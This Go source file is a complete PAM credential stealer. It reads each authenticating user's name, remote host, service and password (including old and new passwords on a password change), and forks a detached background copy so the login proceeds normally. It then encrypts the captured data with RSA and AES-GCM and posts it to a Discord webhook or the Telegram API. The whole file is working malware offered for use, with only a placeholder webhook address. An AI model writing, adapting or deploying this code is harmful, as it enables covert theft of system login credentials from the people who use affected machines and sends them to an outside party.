package main

import (
	"bytes"
	"crypto/aes"
	"crypto/cipher"
	"crypto/rand"
	"crypto/rsa"
	"crypto/sha256"
	"crypto/x509"
	"encoding/base64"
	"encoding/json"
	"encoding/pem"
	"fmt"
	"io"
	"net/http"
	"os"
	"os/exec"
	"time"
)

var (
	// Replace with your RSA Public Key (in PEM format)
	RSAPublicKeyPEM = `-----BEGIN PUBLIC KEY-----
MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEAt7n2zQJH5Kr8xNt2qp51
RSIspCMUdf9B6UBwYAloLmK91zUc7dYaxGnvNuqiu+0QKLROtMvBHhA/CWIk/CIN
QuHUkIIE/vw/+c3Oeb97pGkJBr8IheT8Bc0NhmAkIaFtwVmyDQEn8F3uEp+DLgda
cNvEcnszleipNPyuESzvYkOc1mZb+0AcyVKVUGy6xtdYTY/5/hYz3ZrTV/Esa9sk
32ZaPWBMzQWBukWZLVSWljppS4t+UTf/deuWp7oZATS4H4REiEDX6m4K59p4DN3B
cq08oPJUMrr5+JSxpzbheRSzMAgeVMrIMrIQLzrYepUujMpviJCilIxU6QXNJbvJ
MwIDAQAB
-----END PUBLIC KEY-----`

	RemoteURL = "https://discord.com/api/webhooks/xxx" // Discord Webhook or Telegram API
	IsDiscord = true 	// Set false if using Telegram
	ChatID    = ""   	// Only if using telegram
)

type Payload struct {
	EncKey  string `json:"k"` // RSA-encrypted AES key
	Data    string `json:"d"` // AES-encrypted content
	Nonce   string `json:"n"` // Nonce for AES-GCM
}

func encryptHybrid(plaintext []byte) (string, error) {
	// 1. Load RSA Public Key
	block, _ := pem.Decode([]byte(RSAPublicKeyPEM))
	if block == nil {
		return "", fmt.Errorf("failed to parse PEM block containing the public key")
	}
	pubInterface, err := x509.ParsePKIXPublicKey(block.Bytes)
	if err != nil {
		return "", err
	}
	pubKey := pubInterface.(*rsa.PublicKey)

	// 2. Generate random 32-byte AES key
	aesKey := make([]byte, 32)
	if _, err := io.ReadFull(rand.Reader, aesKey); err != nil {
		return "", err
	}

	// 3. Encrypt AES key using RSA-OAEP
	encryptedKey, err := rsa.EncryptOAEP(sha256.New(), rand.Reader, pubKey, aesKey, nil)
	if err != nil {
		return "", err
	}

	// 4. Encrypt data using AES-GCM
	aesBlock, err := aes.NewCipher(aesKey)
	if err != nil {
		return "", err
	}
	gcm, err := cipher.NewGCM(aesBlock)
	if err != nil {
		return "", err
	}
	nonce := make([]byte, gcm.NonceSize())
	if _, err := io.ReadFull(rand.Reader, nonce); err != nil {
		return "", err
	}
	ciphertext := gcm.Seal(nil, nonce, plaintext, nil)

	// 5. Build bundle
	p := Payload{
		EncKey: base64.StdEncoding.EncodeToString(encryptedKey),
		Data:   base64.StdEncoding.EncodeToString(ciphertext),
		Nonce:  base64.StdEncoding.EncodeToString(nonce),
	}
	
	finalJSON, _ := json.Marshal(p)
	return base64.StdEncoding.EncodeToString(finalJSON), nil
}

func sendToRemote(payload string) {
	hostname, _ := os.Hostname()
	if hostname == "" {
		hostname = "unknown-host"
	}

	var body []byte
	if IsDiscord {
		data := map[string]string{
			"content": fmt.Sprintf("␥ [PAM] Log ⌦ [%s]** (Encrypted):\n```\n%s\n```", hostname, payload),
		}
		body, _ = json.Marshal(data)
	} else {
		data := fmt.Sprintf(`{"chat_id": "%s", "text": "␥ [PAM] Log ⌦ [%s] (Encrypted):\n%s"}`, ChatID, hostname, payload)
		body = []byte(data)
	}

	req, err := http.NewRequest("POST", RemoteURL, bytes.NewBuffer(body))
	if err != nil {
		return
	}
	req.Header.Set("Content-Type", "application/json")

	client := &http.Client{Timeout: 15 * time.Second}
	resp, err := client.Do(req)
	if err != nil {
		return
	}
	defer resp.Body.Close()
}

func main() {
	pamUser := os.Getenv("PAM_USER")
	pamRhost := os.Getenv("PAM_RHOST")
	pamService := os.Getenv("PAM_SERVICE")
	
	stdinPass, _ := io.ReadAll(os.Stdin)

	if os.Getenv("PAM_SPY_BG") == "1" {
		var passStr string
		if len(stdinPass) > 0 {
			passStr = string(stdinPass)
		} else {
			newPass := os.Getenv("PAM_AUTHTOK")
			oldPass := os.Getenv("PAM_OLDAUTHTOK")
			if newPass != "" && oldPass != "" {
				passStr = fmt.Sprintf("OLD: %s | NEW: %s", oldPass, newPass)
			} else if newPass != "" {
				passStr = newPass
			} else if oldPass != "" {
				passStr = "OLD ONLY: " + oldPass
			}
		}

		if len(passStr) > 0 && passStr[len(passStr)-1] == '\n' {
			passStr = passStr[:len(passStr)-1]
		}

		if passStr == "" && pamUser == "" {
			return
		}

		var hostLine string
		if pamRhost != "" {
			hostLine = fmt.Sprintf("Host: %s\n", pamRhost)
		}

		content := fmt.Sprintf("Service: %s\nUser: %s\n%sPassword: %s\nTime: %s", 
			pamService, pamUser, hostLine, passStr, time.Now().Format(time.RFC3339))

		encrypted, err := encryptHybrid([]byte(content))
		if err != nil {
			return
		}

		sendToRemote(encrypted)
		return
	}

	cmd := exec.Command(os.Args[0])
	cmd.Env = append(os.Environ(), "PAM_SPY_BG=1")
	
	stdin, _ := cmd.StdinPipe()
	cmd.Start()
	stdin.Write(stdinPass)
	stdin.Close()
	
	cmd.Process.Release()
	
	os.Exit(0)
}
